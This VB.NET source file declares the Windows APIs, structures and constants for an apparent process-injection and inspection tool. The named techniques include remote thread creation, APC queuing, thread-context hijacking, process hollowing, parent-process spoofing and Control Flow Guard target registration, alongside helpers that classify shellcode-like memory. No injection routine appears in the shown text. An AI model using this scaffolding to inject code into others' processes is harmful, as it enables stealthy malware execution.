Option Strict On
Option Infer On

Imports System.Linq
Imports System.Runtime.InteropServices
Imports System.Text
Imports System.Threading
Imports System.Diagnostics

Public Module XExeAndXDll
    ' Windows API declarations
    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function VirtualAllocEx(hProcess As IntPtr, lpAddress As IntPtr, dwSize As UInteger, flAllocationType As UInteger, flProtect As UInteger) As IntPtr
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function VirtualFreeEx(hProcess As IntPtr, lpAddress As IntPtr, dwSize As UInteger, dwFreeType As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function VirtualProtectEx(hProcess As IntPtr, lpAddress As IntPtr, dwSize As UInteger, flNewProtect As UInteger, ByRef lpOldProtect As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function WriteProcessMemory(hProcess As IntPtr, lpBaseAddress As IntPtr, lpBuffer As Byte(), nSize As UInteger, ByRef lpNumberOfBytesWritten As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function CreateRemoteThread(hProcess As IntPtr, lpThreadAttributes As IntPtr, dwStackSize As UInteger, lpStartAddress As IntPtr, lpParameter As IntPtr, dwCreationFlags As UInteger, ByRef lpThreadId As UInteger) As IntPtr
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Ansi)>
    Private Function GetProcAddress(hModule As IntPtr, lpProcName As String) As IntPtr
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Function GetModuleHandle(lpModuleName As String) As IntPtr
    End Function

    ' Legacy `ReadProcessMemory` and `VirtualQueryEx` with `Integer` SIZE_T
    ' parameters have been removed.  All callers in this file go through the
    ' Rpm / Vqe wrappers (defined below), which route through the SIZE_T-
    ' correct `ReadProcessMemorySized` / `VirtualQueryExSized` aliases.
    ' Correctly-signed aliases:  The Windows
    ' x64 ABI makes `nSize`, `dwLength`, `*lpNumberOfBytesRead` and the return
    ' values of VirtualQueryEx **64-bit** (SIZE_T), but the legacy declarations
    ' use `Integer` (32-bit).  For the by-value size params that's harmless
    ' because .NET zero-extends 32-bit args into R9/stack when passing to a
    ' SIZE_T slot; for the ByRef bytes-read pointer it is NOT harmless — the
    ' native function writes 8 bytes to a 4-byte managed Int32 slot, which
    ' corrupts whatever sits in the next 4 bytes of the stack frame.  That
    ' manifests intermittently as ExecutionEngineException once the trampled
    ' bytes happen to hold a live managed reference or a saved register.
    ' Use these aliases in paths that must be correct; migrate legacy callers
    ' opportunistically.
    <DllImport("kernel32.dll", EntryPoint:="ReadProcessMemory", SetLastError:=True)>
    Private Function ReadProcessMemorySized(hProcess As IntPtr,
                                            lpBaseAddress As IntPtr,
                                            lpBuffer As Byte(),
                                            nSize As IntPtr,
                                            ByRef lpNumberOfBytesRead As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", EntryPoint:="VirtualQueryEx", SetLastError:=True)>
    Private Function VirtualQueryExSized(hProcess As IntPtr,
                                         lpAddress As IntPtr,
                                         ByRef lpBuffer As MEMORY_BASIC_INFORMATION,
                                         dwLength As IntPtr) As IntPtr
    End Function

    ' Int32-friendly wrappers around the SIZE_T-correct P/Invokes above.
    ' Legacy `ReadProcessMemory` / `VirtualQueryEx` callers in this file use
    ' `Dim bytesRead As Integer`, which exposes them to the ByRef SIZE_T*
    ' overflow bug; routing them through these wrappers makes the actual
    ' kernel call use proper SIZE_T slots while keeping the Int32 call-site
    ' contract intact.  Every caller reads at most a few MB per call so the
    ' Int32 cap is safe.
    Private Function Rpm(hProcess As IntPtr, lpBaseAddress As IntPtr,
                         lpBuffer As Byte(), nSize As Integer,
                         ByRef bytesRead As Integer) As Boolean
        Dim nativeRead As IntPtr = IntPtr.Zero
        Dim ok As Boolean = ReadProcessMemorySized(hProcess, lpBaseAddress, lpBuffer,
                                                    New IntPtr(nSize), nativeRead)
        bytesRead = CInt(Math.Min(CLng(nSize), nativeRead.ToInt64()))
        Return ok
    End Function

    Private Function Vqe(hProcess As IntPtr, lpAddress As IntPtr,
                         ByRef lpBuffer As MEMORY_BASIC_INFORMATION,
                         dwLength As Integer) As Integer
        Dim ret As IntPtr = VirtualQueryExSized(hProcess, lpAddress, lpBuffer, New IntPtr(dwLength))
        Return CInt(Math.Min(CLng(dwLength), ret.ToInt64()))
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function GetExitCodeThread(hThread As IntPtr,
                                   ByRef lpExitCode As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function GetExitCodeProcess(hProcess As IntPtr,
                                        ByRef lpExitCode As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function IsWow64Process(hProcess As IntPtr,
                                    ByRef wow64Process As Boolean) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function TerminateThread(hThread As IntPtr, dwExitCode As UInteger) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function TerminateProcess(hProcess As IntPtr,
                                       uExitCode As UInteger) As Boolean
    End Function

    ' ── Thread manipulation ───────────────────────────────────────────────────
    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function OpenThread(dwDesiredAccess As UInteger, bInheritHandle As Boolean, dwThreadId As UInteger) As IntPtr
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function SuspendThread(hThread As IntPtr) As UInteger
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function ResumeThread(hThread As IntPtr) As UInteger
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function GetThreadContext(hThread As IntPtr, lpContext As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function SetThreadContext(hThread As IntPtr, lpContext As IntPtr) As Boolean
    End Function

    <DllImport("ntdll.dll")>
    Private Function NtAlertThread(hThread As IntPtr) As Integer
    End Function

    ' ThreadQuerySetWin32StartAddress (info class 9) returns the address the
    ' thread was created at.  Used by the manual-map eject path to refuse
    ' when the DLL owns any threads — freeing the image would unwind through
    ' released pages the moment those threads exit.
    <DllImport("ntdll.dll")>
    Private Function NtQueryInformationThread(hThread As IntPtr,
                                              ThreadInformationClass As Integer,
                                              ThreadInformation As IntPtr,
                                              ThreadInformationLength As UInteger,
                                              ByRef ReturnLength As UInteger) As Integer
    End Function

    Private Const THREAD_QUERY_LIMITED_INFORMATION As UInteger = &H800UI
    Private Const ThreadQuerySetWin32StartAddress As Integer = 9

    <DllImport("user32.dll", SetLastError:=True)>
    Private Function PostThreadMessage(idThread As UInteger, Msg As UInteger, wParam As IntPtr, lParam As IntPtr) As Boolean
    End Function

    Private Delegate Function EnumWindowsProc(hWnd As IntPtr, lParam As IntPtr) As Boolean

    <DllImport("user32.dll")>
    Private Function EnumThreadWindows(dwThreadId As UInteger, lpfn As EnumWindowsProc, lParam As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function Wow64GetThreadContext(hThread As IntPtr, lpContext As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function Wow64SetThreadContext(hThread As IntPtr, lpContext As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function QueueUserAPC(pfnAPC As IntPtr, hThread As IntPtr, dwData As UIntPtr) As UInteger
    End Function

    <DllImport("ntdll.dll")>
    Private Function NtUnmapViewOfSection(hProcess As IntPtr, lpBaseAddress As IntPtr) As Integer
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Unicode, EntryPoint:="CreateProcessW")>
    Private Function CreateProcessLocal(lpApplicationName As String, lpCommandLine As String,
                                        lpProcessAttributes As IntPtr, lpThreadAttributes As IntPtr,
                                        bInheritHandles As Boolean, dwCreationFlags As UInteger,
                                        lpEnvironment As IntPtr, lpCurrentDirectory As String,
                                        ByRef lpStartupInfo As STARTUPINFO_LOCAL,
                                        ByRef lpProcessInformation As PROCESS_INFORMATION_LOCAL) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Unicode, EntryPoint:="CreateProcessW")>
    Private Function CreateProcessLocalEx(lpApplicationName As String, lpCommandLine As String,
                                          lpProcessAttributes As IntPtr, lpThreadAttributes As IntPtr,
                                          bInheritHandles As Boolean, dwCreationFlags As UInteger,
                                          lpEnvironment As IntPtr, lpCurrentDirectory As String,
                                          ByRef lpStartupInfo As STARTUPINFO_LOCAL_EX,
                                          ByRef lpProcessInformation As PROCESS_INFORMATION_LOCAL) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function InitializeProcThreadAttributeList(
        lpAttributeList As IntPtr, dwAttributeCount As UInteger,
        dwFlags As UInteger, ByRef lpSize As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function UpdateProcThreadAttribute(
        lpAttributeList As IntPtr, dwFlags As UInteger,
        Attribute As IntPtr, lpValue As IntPtr, cbSize As UIntPtr,
        lpPreviousValue As IntPtr, lpReturnSize As IntPtr) As Boolean
    End Function

    <DllImport("kernel32.dll")>
    Private Sub DeleteProcThreadAttributeList(lpAttributeList As IntPtr)
    End Sub

    <DllImport("ntdll.dll", EntryPoint:="NtQueryInformationProcess")>
    Private Function NtQueryInformationProcess_Local(hProcess As IntPtr, processInfoClass As Integer,
                                                      ByRef processInformation As PROCESS_BASIC_INFO,
                                                      processInformationLength As UInteger,
                                                      ByRef returnLength As UInteger) As Integer
    End Function

    ' ProcessWow64Information (class 26) — returns the 32-bit PEB address for a WOW64 process.
    <DllImport("ntdll.dll", EntryPoint:="NtQueryInformationProcess")>
    Private Function NtQueryInformationProcess_Wow64Peb(hProcess As IntPtr, processInfoClass As Integer,
                                                          ByRef peb32Address As IntPtr,
                                                          processInformationLength As UInteger,
                                                          ByRef returnLength As UInteger) As Integer
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Function Thread32First(hSnapshot As IntPtr, ByRef lpte As THREADENTRY32) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Function Thread32Next(hSnapshot As IntPtr, ByRef lpte As THREADENTRY32) As Boolean
    End Function

    ' Returns the active mitigation policy for a process.
    ' MitigationPolicy 4 = ProcessControlFlowGuardPolicy.
    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function GetProcessMitigationPolicy(hProcess As IntPtr,
                                                 MitigationPolicy As Integer,
                                                 lpBuffer As IntPtr,
                                                 dwLength As UInteger) As Boolean
    End Function

    ' Registers address ranges in a remote process's CFG (Control Flow Guard) bitmap
    ' as valid indirect-call targets.  The OffsetInformation pointer points to an array
    ' of {Offset: ULONG_PTR, Flags: ULONG_PTR} entries; Flags=1 means valid target.
    ' Re-exported by kernel32.dll on Windows 8.1+.
    <DllImport("kernel32.dll", SetLastError:=True)>
    Private Function SetProcessValidCallTargets(hProcess As IntPtr,
                                                 VirtualAddress As IntPtr,
                                                 RegionSize As UIntPtr,
                                                 NumberOfOffsets As UInteger,
                                                 OffsetInformation As IntPtr) As Boolean
    End Function

    ' Calling convention for 32-bit targets — controls whether the stub emits
    ' ADD ESP,N after the call (caller-cleans __cdecl) or relies on the callee
    ' to clean the stack (__stdcall / __fastcall / __thiscall).
    Public Enum CallingConvention32
        Stdcall   ' callee cleans (Win32 default)
        Cdecl     ' caller cleans (all CRT functions: printf, malloc, etc.)
        Fastcall  ' first two args in ECX/EDX, callee cleans remainder
    End Enum

    Public Class RemoteCallResult
        Public Property ReturnValue As Long
        Public Property LastError As Long
        Public Property ErrnoValue As Integer   ' CRT errno — only valid when ReadErrno was requested
        Public Property Succeeded As Boolean
        Public Property TimedOut As Boolean
        Public Property Cancelled As Boolean
        ' True when the call returned STATUS_SUCCESS (ReturnValue = 0) but every
        ' auto-allocated output-pointer buffer read back as all-zero bytes.
        ' This typically indicates a rebase or addressing bug: the callee wrote
        ' its output to a different address than the one we read back from.
        ' Check that the pointer passed <em>as the argument</em> is the remote
        ' address of the output buffer, not a local address.
        Public Property SuspectNullOutputs As Boolean
    End Class

    Public Class InjectionResult
        Public Property Succeeded As Boolean
        Public Property Message As String = String.Empty
        Public Property Win32Error As Integer
        Public Property LoadedModuleHandle As ULong   ' non-zero on successful DLL inject
        Public Property SpawnedProcessId As UInteger  ' non-zero on successful EXE spawn

        Public Shared Function Ok(moduleHandle As ULong) As InjectionResult
            Return New InjectionResult With {
                .Succeeded = True,
                .Message = "Injection succeeded.",
                .LoadedModuleHandle = moduleHandle
            }
        End Function

        Public Shared Function Fail(message As String, Optional win32Err As Integer = 0) As InjectionResult
            Dim w32msg As String = If(win32Err <> 0,
                $" (Win32 error {win32Err}: {Win32ErrorMessage(win32Err)})", "")
            Return New InjectionResult With {
                .Succeeded = False,
                .Message = message & w32msg,
                .Win32Error = win32Err
            }
        End Function
    End Class

    Public Class ThreadRegisters
        Public Property Rip As ULong
        Public Property Rsp As ULong
        Public Property Rax As ULong
        Public Property Rcx As ULong
        Public Property Rdx As ULong
        Public Property Rbx As ULong
        Public Property Rbp As ULong
        Public Property Rsi As ULong
        Public Property Rdi As ULong
        Public Property R8 As ULong
        Public Property R9 As ULong
        Public Property R10 As ULong
        Public Property R11 As ULong
        Public Property R12 As ULong
        Public Property R13 As ULong
        Public Property R14 As ULong
        Public Property R15 As ULong
        Public Property EFlags As UInteger
        Public Property SegCs As UShort
        Public Property SegDs As UShort
        Public Property SegEs As UShort
        Public Property SegFs As UShort
        Public Property SegGs As UShort
        Public Property SegSs As UShort
        Public Property Dr0 As ULong
        Public Property Dr1 As ULong
        Public Property Dr2 As ULong
        Public Property Dr3 As ULong
        Public Property Dr6 As ULong
        Public Property Dr7 As ULong
        Public Property ErrorMessage As String = ""
        Public ReadOnly Property Success As Boolean
            Get
                Return String.IsNullOrWhiteSpace(ErrorMessage)
            End Get
        End Property
    End Class

    Public Class ThreadHijackResult
        Public Property Succeeded As Boolean
        Public Property Message As String = ""
        Public Property OriginalRip As ULong
    End Class

    Public Class HookResult
        Public Property ModuleName As String = ""
        Public Property FunctionName As String = ""
        Public Property ExpectedVa As ULong
        Public Property FirstBytes As String = ""
        Public Property HookType As String = "Clean"
        Public Property IsHooked As Boolean
        ' Resolved jump target for MOVABS-style / JMP32 hooks — the module the
        ' trampoline lands in ("Docker Desktop.exe", "wintun.dll", etc.).
        ' Empty when the target is anonymous (allocated memory outside every
        ' loaded image) or the hook is not a jump-shaped hook.
        Public Property TargetVa As ULong
        Public Property TargetModule As String = ""
    End Class

    Public Function IsRemoteProcess32Bit(processId As Integer) As Boolean
        Dim hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return False
        Try
            Dim isWow64 As Boolean = False
            If IsWow64Process(hProc, isWow64) Then Return isWow64
            Return False
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    ' Display-friendly bitness for the process list. Unlike IsRemoteProcess32Bit
    ' (whose False-on-failure fallback is fine for callers picking a compile
    ' target), this distinguishes "confirmed 64-bit" from "couldn't tell"
    ' (protected process, insufficient privilege, etc.) so the grid doesn't
    ' silently mislabel processes it couldn't actually query.
    Public Function GetProcessBitnessLabel(processId As Integer) As String
        Dim hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return "N/A"
        Try
            Dim isWow64 As Boolean = False
            If Not IsWow64Process(hProc, isWow64) Then Return "N/A"
            Return If(isWow64, "32-bit", "64-bit")
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Function Module32First(hSnapshot As IntPtr, ByRef lpme As MODULEENTRY32) As Boolean
    End Function

    <DllImport("kernel32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Function Module32Next(hSnapshot As IntPtr, ByRef lpme As MODULEENTRY32) As Boolean
    End Function

    ' ── Toolhelp32 – for enumerating modules in a remote process ──────────────
    Private ReadOnly INVALID_HANDLE_VALUE As New IntPtr(-1)

    <StructLayout(LayoutKind.Sequential, CharSet:=CharSet.Auto)>
    Private Structure MODULEENTRY32
        Public dwSize As UInteger
        Public th32ModuleID As UInteger
        Public th32ProcessID As UInteger
        Public GlblcntUsage As UInteger
        Public ProccntUsage As UInteger
        Public modBaseAddr As IntPtr
        Public modBaseSize As UInteger
        Public hModule As IntPtr
        <MarshalAs(UnmanagedType.ByValTStr, SizeConst:=256)>
        Public szModule As String
        <MarshalAs(UnmanagedType.ByValTStr, SizeConst:=260)>
        Public szExePath As String
    End Structure

    Public Class MemoryRegionResult
        Public Property Region As MEMORY_BASIC_INFORMATION
        Public Property Data As Byte()
    End Class

    <StructLayout(LayoutKind.Sequential)>
    Public Structure MEMORY_BASIC_INFORMATION
        Public BaseAddress As IntPtr
        Public AllocationBase As IntPtr
        Public AllocationProtect As UInteger
        Public RegionSize As IntPtr
        Public State As UInteger
        Public Protect As UInteger
        Public Type As UInteger
    End Structure

    ' Classification for an executable-code address that the module snapshot
    ' didn't cover — used to decide whether a "not in any registered module"
    ' SEH / stack frame is genuinely suspicious or just a legit mapped code
    ' region.  See ClassifyRemoteAddress below for the full rationale; the
    ' short version is that WinUI 3 XAML runtime code lives in MEM_MAPPED
    ' EXECUTE_READ regions that Toolhelp / PSAPI don't enumerate, so those
    ' would otherwise render as "shellcode" red flags on every WinUI target.
    Public Enum RemoteRegionCategory
        Unknown = 0             ' query failed, freed, reserved-only, or non-committed
        InImageModule = 1       ' MEM_IMAGE — normally caught by ProcessModuleSnapshot too
        MappedRuntimeCode = 2   ' MEM_MAPPED + executable — WinUI/XAML/JIT/R2R legit code
        PrivateShellcode = 3    ' MEM_PRIVATE + PAGE_EXECUTE_READWRITE — RWX buffer shape
        PrivateManualMap = 4    ' MEM_PRIVATE + PAGE_EXECUTE_READ — RX manual-map shape
        PrivateOther = 5        ' MEM_PRIVATE + non-executable — data page
    End Enum

    ' Categorises a remote address by running one VirtualQueryEx against it.
    ' Callers use this to distinguish legit mapped runtime code (WinUI XAML,
    ' NGen/R2R, JIT arenas — MEM_MAPPED + RX) from shellcode-shaped private
    ' RWX buffers.  Cheap: one VirtualQueryEx per call.  Two overloads: the
    ' hProcess variant is what to call in a loop when you already hold a
    ' handle (SEH walker does this).
    Public Function ClassifyRemoteAddress(hProcess As IntPtr, addr As ULong) As RemoteRegionCategory
        If hProcess = IntPtr.Zero OrElse addr = 0UL Then Return RemoteRegionCategory.Unknown
        Dim mbi As New MEMORY_BASIC_INFORMATION()
        Dim n As Integer = Vqe(hProcess, New IntPtr(CLng(addr)), mbi, Marshal.SizeOf(mbi))
        If n = 0 Then Return RemoteRegionCategory.Unknown
        If mbi.State <> MEM_COMMIT Then Return RemoteRegionCategory.Unknown
        Dim execMask As UInteger =
            PAGE_EXECUTE Or PAGE_EXECUTE_READ Or PAGE_EXECUTE_READWRITE Or PAGE_EXECUTE_WRITECOPY
        Dim isExec As Boolean = (mbi.Protect And execMask) <> 0UI
        If (mbi.Type And MEM_IMAGE) <> 0UI Then Return RemoteRegionCategory.InImageModule
        If (mbi.Type And MEM_MAPPED) <> 0UI Then
            If isExec Then Return RemoteRegionCategory.MappedRuntimeCode
            Return RemoteRegionCategory.PrivateOther
        End If
        If (mbi.Type And MEM_PRIVATE) <> 0UI Then
            If (mbi.Protect And PAGE_EXECUTE_READWRITE) <> 0UI Then Return RemoteRegionCategory.PrivateShellcode
            If isExec Then Return RemoteRegionCategory.PrivateManualMap
            Return RemoteRegionCategory.PrivateOther
        End If
        Return RemoteRegionCategory.Unknown
    End Function

    Public Function ClassifyRemoteAddress(processId As Integer, addr As ULong) As RemoteRegionCategory
        Dim hProc As IntPtr = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return RemoteRegionCategory.Unknown
        Try
            Return ClassifyRemoteAddress(hProc, addr)
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    <StructLayout(LayoutKind.Sequential)>
    Private Structure THREADENTRY32
        Public dwSize As UInteger
        Public cntUsage As UInteger
        Public th32ThreadID As UInteger
        Public th32OwnerProcessID As UInteger
        Public tpBasePri As Integer
        Public tpDeltaPri As Integer
        Public dwFlags As UInteger
    End Structure

    <StructLayout(LayoutKind.Sequential, CharSet:=CharSet.Unicode)>
    Private Structure STARTUPINFO_LOCAL
        Public cb As UInteger
        Public lpReserved As String
        Public lpDesktop As String
        Public lpTitle As String
        Public dwX As UInteger
        Public dwY As UInteger
        Public dwXSize As UInteger
        Public dwYSize As UInteger
        Public dwXCountChars As UInteger
        Public dwYCountChars As UInteger
        Public dwFillAttribute As UInteger
        Public dwFlags As UInteger
        Public wShowWindow As UShort
        Public cbReserved2 As UShort
        Public lpReserved2 As IntPtr
        Public hStdInput As IntPtr
        Public hStdOutput As IntPtr
        Public hStdError As IntPtr
    End Structure

    ' STARTUPINFOEXW — STARTUPINFOW with the attribute list pointer appended.
    ' cb must be set to Marshal.SizeOf(GetType(STARTUPINFO_LOCAL_EX)) = 112 on x64.
    <StructLayout(LayoutKind.Sequential, CharSet:=CharSet.Unicode)>
    Private Structure STARTUPINFO_LOCAL_EX
        Public cb As UInteger
        Public lpReserved As String
        Public lpDesktop As String
        Public lpTitle As String
        Public dwX As UInteger
        Public dwY As UInteger
        Public dwXSize As UInteger
        Public dwYSize As UInteger
        Public dwXCountChars As UInteger
        Public dwYCountChars As UInteger
        Public dwFillAttribute As UInteger
        Public dwFlags As UInteger
        Public wShowWindow As UShort
        Public cbReserved2 As UShort
        Public lpReserved2 As IntPtr
        Public hStdInput As IntPtr
        Public hStdOutput As IntPtr
        Public hStdError As IntPtr
        Public lpAttributeList As IntPtr
    End Structure

    <StructLayout(LayoutKind.Sequential)>
    Private Structure PROCESS_INFORMATION_LOCAL
        Public hProcess As IntPtr
        Public hThread As IntPtr
        Public dwProcessId As UInteger
        Public dwThreadId As UInteger
    End Structure

    <StructLayout(LayoutKind.Sequential)>
    Private Structure PROCESS_BASIC_INFO
        Public ExitStatus As IntPtr
        Public PebBaseAddress As IntPtr
        Public AffinityMask As IntPtr
        Public BasePriority As IntPtr
        Public UniqueProcessId As IntPtr
        Public InheritedFromUniqueProcessId As IntPtr
    End Structure

    Public Class MemoryRegionInfo
        Public Property BaseAddress As ULong
        Public Property RegionSize As Integer
        Public Property Protection As String = ""
        Public Property IsReadable As Boolean
        Public Property IsExecutable As Boolean
        Public Property Bytes As Byte()
        Public Property SourceName As String = ""
    End Class

    Public Class DisassemblyInstruction
        Public Property Address As ULong
        Public Property Offset As Integer
        Public Property Size As Integer
        Public Property BytesHex As String = ""
        Public Property Mnemonic As String = ""
        Public Property Operands As String = ""
        Public Property Text As String = ""
    End Class

    Public Class RegionDisassemblyResult
        Public Property BaseAddress As ULong
        Public Property RegionSize As Integer
        Public Property SourceName As String = ""
        Public Property Protection As String = ""
        Public Property InstructionCount As Integer
        Public Property Instructions As New List(Of DisassemblyInstruction)
        Public Property ErrorMessage As String = ""

        Public ReadOnly Property Success As Boolean
            Get
                Return String.IsNullOrWhiteSpace(ErrorMessage)
            End Get
        End Property
    End Class

    Private Structure RemoteAlloc
        Public Ptr As IntPtr
        Public Size As Integer
        Public TypeName As String
    End Structure

    ' Process access rights
    Private Const PROCESS_CREATE_THREAD As UInteger = &H2UI
    Private Const PROCESS_VM_OPERATION As UInteger = &H8UI
    Private Const PROCESS_VM_WRITE As UInteger = &H20UI
    Const PROCESS_TERMINATE As UInteger = &H1
    Private Const PROCESS_CREATE_PROCESS As UInteger = &H80UI
    Private Const EXTENDED_STARTUPINFO_PRESENT As UInteger = &H80000UI
    Private Const PROC_THREAD_ATTRIBUTE_PARENT_PROCESS As UInteger = &H20000UI


    ' Memory allocation / state constants
    Private Const MEM_COMMIT As UInteger = &H1000UI
    Private Const MEM_RELEASE As UInteger = &H8000UI
    Private Const MEM_RESERVE As UInteger = &H2000UI
    Private Const MEM_FREE As UInteger = &H10000UI
    Private Const PAGE_NOACCESS As UInteger = &H1UI
    Private Const PAGE_READONLY As UInteger = &H2UI
    Private Const PAGE_WRITECOPY As UInteger = &H8UI
    Private Const PAGE_EXECUTE As UInteger = &H10UI
    Private Const PAGE_EXECUTE_READ As UInteger = &H20UI
    Private Const PAGE_EXECUTE_READWRITE As UInteger = &H40UI
    Private Const PAGE_EXECUTE_WRITECOPY As UInteger = &H80UI

    ' IMAGE_SECTION_HEADER.Characteristics flags used for post-hollow re-protection.
    Private Const IMAGE_SCN_MEM_EXECUTE As UInteger = &H20000000UI
    Private Const IMAGE_SCN_MEM_READ As UInteger = &H40000000UI
    Private Const IMAGE_SCN_MEM_WRITE As UInteger = &H80000000UI
    Private Const INFINITE As UInteger = &HFFFFFFFFUI

    ' WaitForSingleObject return values
    Private Const WAIT_TIMEOUT As UInteger = &H102UI
    Private Const WAIT_FAILED As UInteger = &HFFFFFFFFUI

    ' Memory type constants (MEMORY_BASIC_INFORMATION.Type)
    Private Const MEM_PRIVATE As UInteger = &H20000UI
    Private Const MEM_MAPPED As UInteger = &H40000UI
    Private Const MEM_IMAGE As UInteger = &H1000000UI

    ' PAGE_GUARD modifier — reading a guard page raises an AV; must be excluded
    Private Const PAGE_GUARD As UInteger = &H100UI

    ' ── Thread access rights ──────────────────────────────────────────────────
    Private Const THREAD_TERMINATE As UInteger = &H1UI
    Private Const THREAD_SUSPEND_RESUME As UInteger = &H2UI
    Private Const THREAD_GET_CONTEXT As UInteger = &H8UI
    Private Const THREAD_SET_CONTEXT As UInteger = &H10UI
    Private Const THREAD_QUERY_INFORMATION As UInteger = &H40UI
    Private Const THREAD_ALL_ACCESS As UInteger = &H1FFFFUI

    ' ── x64 CONTEXT constants ─────────────────────────────────────────────────
    ' CONTEXT is 16-byte aligned, total size 1232 bytes on x64.
    ' Field byte offsets are from winnt.h — do NOT change these.
    Private Const CONTEXT64_SIZE As Integer = 1232
    Private Const CONTEXT_FULL As UInteger = &H10000BUI   ' CONTROL|INTEGER|SEGMENTS
    ' CONTROL|INTEGER|SEGMENTS|DEBUG_REGISTERS — CONTEXT_FULL doesn't include
    ' the DR* set, so a plain GetThreadRegisters() would leave them zero.
    ' OR in DEBUG (0x10) so callers see the hardware-BP slots.
    Private Const CONTEXT_FULL_WITH_DEBUG As UInteger = &H10001BUI
    Private Const CTX_FLAGS_OFF As Integer = &H30
    Private Const CTX_EFLAGS_OFF As Integer = &H44
    Private Const CTX_SEGCS_OFF As Integer = &H38
    Private Const CTX_SEGDS_OFF As Integer = &H3A
    Private Const CTX_SEGES_OFF As Integer = &H3C
    Private Const CTX_SEGFS_OFF As Integer = &H3E
    Private Const CTX_SEGGS_OFF As Integer = &H40
    Private Const CTX_SEGSS_OFF As Integer = &H42
    Private Const CTX_DR0_OFF As Integer = &H48
    Private Const CTX_DR1_OFF As Integer = &H50
    Private Const CTX_DR2_OFF As Integer = &H58
    Private Const CTX_DR3_OFF As Integer = &H60
    Private Const CTX_DR6_OFF As Integer = &H68
    Private Const CTX_DR7_OFF As Integer = &H70
    Private Const CTX_RAX_OFF As Integer = &H78
    Private Const CTX_RCX_OFF As Integer = &H80
    Private Const CTX_RDX_OFF As Integer = &H88
    Private Const CTX_RBX_OFF As Integer = &H90
    Private Const CTX_RSP_OFF As Integer = &H98
    Private Const CTX_RBP_OFF As Integer = &HA0
    Private Const CTX_RSI_OFF As Integer = &HA8
    Private Const CTX_RDI_OFF As Integer = &HB0
    Private Const CTX_R8_OFF As Integer = &HB8
    Private Const CTX_R9_OFF As Integer = &HC0
    Private Const CTX_R10_OFF As Integer = &HC8
    Private Const CTX_R11_OFF As Integer = &HD0
    Private Const CTX_R12_OFF As Integer = &HD8
    Private Const CTX_R13_OFF As Integer = &HE0
    Private Const CTX_R14_OFF As Integer = &HE8
    Private Const CTX_R15_OFF As Integer = &HF0
    Private Const CTX_RIP_OFF As Integer = &HF8

    ' ── Process creation ──────────────────────────────────────────────────────
    Private Const CREATE_SUSPENDED As UInteger = &H4UI
    Private Const TH32CS_SNAPTHREAD As UInteger = &H4UI
    Private Const ProcessBasicInformation_Class As Integer = 0
    Private Const ProcessWow64Information_Class As Integer = 26
    Private Const PEB_IMAGEBASE_OFFSET_X64 As Integer = &H10
    Private Const PEB_IMAGEBASE_OFFSET_X86 As Integer = &H8

    ' ── WOW64_CONTEXT (x86 thread context, queried from a 64-bit host) ───────
    ' Total structure size = 0x2CC = 716 bytes.  Offsets from winnt.h.
    Private Const WOW64_CONTEXT_SIZE As Integer = &H2CC
    Private Const WOW64_CTX_FLAGS_OFF As Integer = &H0
    Private Const WOW64_CTX_DR0_OFF As Integer = &H4
    Private Const WOW64_CTX_DR1_OFF As Integer = &H8
    Private Const WOW64_CTX_DR2_OFF As Integer = &HC
    Private Const WOW64_CTX_DR3_OFF As Integer = &H10
    Private Const WOW64_CTX_DR6_OFF As Integer = &H14
    Private Const WOW64_CTX_DR7_OFF As Integer = &H18
    Private Const WOW64_CTX_SEGGS_OFF As Integer = &H8C
    Private Const WOW64_CTX_SEGFS_OFF As Integer = &H90
    Private Const WOW64_CTX_SEGES_OFF As Integer = &H94
    Private Const WOW64_CTX_SEGDS_OFF As Integer = &H98
    Private Const WOW64_CTX_ECX_OFF As Integer = &HAC
    Private Const WOW64_CTX_EAX_OFF As Integer = &HB0
    Private Const WOW64_CTX_EIP_OFF As Integer = &HB8
